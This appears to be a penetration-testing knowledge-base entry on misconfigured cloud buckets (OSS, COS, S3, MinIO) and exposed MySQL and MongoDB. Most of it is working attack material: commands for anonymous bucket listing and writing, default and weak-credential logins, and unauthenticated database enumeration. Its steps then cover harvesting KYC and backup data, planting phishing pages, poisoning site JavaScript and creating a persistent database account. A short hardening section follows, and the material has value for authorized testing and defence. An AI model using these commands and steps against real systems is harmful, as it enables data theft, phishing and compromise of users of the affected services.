---
title: Exposed Object and Data Storage (OSS / S3 / MinIO / MySQL / MongoDB)
cve: None (configuration flaw)
severity: high
cvss: 8.6
product: Alibaba Cloud OSS / Tencent Cloud COS / AWS S3 / MinIO / MySQL / MongoDB
versions: Any
ports: 80, 443, 9000, 3306, 27017
keywords: oss, s3, bucket, minio, mongodb, mysql, weak credentials, listing, kyc
verified: false
sources: Compiled from public sources (business logic / implementation / configuration flaw class, no CVE; see references at end)
---

## Fingerprinting

- Resource URLs: `*.oss-cn-*.aliyuncs.com`, `*.cos.ap-*.myqcloud.com`, `*.s3.*.amazonaws.com`, `:9000` (MinIO console), `:27017`, `:3306`.
- `ossUrl`, `bucketName`, `Expires`, `OSSAccessKeyId` in frontend JS / `config.js` / download links.

## Prerequisites

- Object storage: Bucket ACL is `public-read` / `public-read-write` (or bucket policy allows anonymous List).
- Databases: externally reachable + weak credentials (`root/root`, `root/123456`, `admin/admin`, MongoDB without authentication).

## PoC

```bash
# 1) OSS / COS / S3 anonymous listing
curl -s 'https://bucket.oss-cn-hangzhou.aliyuncs.com/?prefix=&max-keys=100'
curl -s 'https://bucket-1250000000.cos.ap-guangzhou.myqcloud.com/?prefix='
aws s3 ls s3://bucket --no-sign-request

# 2) Writability check (write only a harmless probe, then delete it)
curl -X PUT 'https://bucket.oss-cn-hangzhou.aliyuncs.com/probe.txt' -d 'probe'

# 3) MinIO default credentials
curl -s http://target:9000/minio/health/live
# Console admin / minioadmin, or minioadmin/minioadmin

# 4) MongoDB without authentication
mongosh "mongodb://target:27017" --quiet --eval 'db.adminCommand({listDatabases:1})'

# 5) MySQL weak credentials
mysql -h target -uroot -p'root' -e 'select version(); show databases;'
```

## Exploitation Steps

1. Collect bucket/DB hostnames from the frontend and logs (direct links to images, attachments, and statement PDFs work best).
2. List → classify by key prefix (`kyc/`, `withdraw/`, `avatar/`, `backup/`, `sql/`); `backup/` and `sql/` are often full database dumps.
3. Writable bucket → upload an HTML file as a "display XSS/phishing page", or overwrite business JS for poisoning (a high-impact action; only perform within authorized scope).
4. After getting into the DB, check privileges first: MySQL `show grants`, Mongo `db.getUser()`; if you can write, create a read-only account for long-term observation—do not modify business data.
5. Evidence: 1 object name + ETag/size + one `select` result; state the data category and estimated volume in the report (do not paste ID document images).

## Remediation and Mitigation (Hardening)

- Make all buckets private + presigned URLs (short validity); disable anonymous List/Put; enable access logging and anomaly alerting.
- Change MinIO default credentials and restrict to internal access; separate console and API ports.
- MySQL/MongoDB: listen on internal network only, strong passwords, least-privilege accounts; enable `authorization: enabled` on MongoDB.
- Periodically scan for "public buckets / exposed DBs"; turn the first two PoC items above into a self-check script.

## References

- AWS S3 Block Public Access documentation; Alibaba Cloud OSS permissions and ACL; MongoDB Security Checklist.
